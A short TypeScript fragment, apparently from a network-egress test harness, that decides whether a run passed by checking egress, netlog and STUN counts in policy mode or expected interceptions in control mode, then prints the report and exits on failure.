const observed = report["probeResults"] !== null && Number.isFinite(netlogTotal);
report["passed"] =
  observed &&
  (mode === "policy"
    ? (entry !== "write" || rendered) &&
      totalEgress === 0 &&
      netlogTotal === 0 &&
      stunTotal === 0 &&
      report["scenarios"]["reload"]?.shellRequests === 1
    : mode === "control"
      ? CONTROL_INTERCEPTED.every((tag) => intercepted[tag]) &&
        CONTROL_NETLOG.every((tag) => (report["netlog"] as Record<string, unknown>)[tag]) &&
        CONTROL_STUN.every((line) => stun[line])
      : true);
console.log(JSON.stringify(report, null, 2));
if (!report["passed"]) process.exit(1);
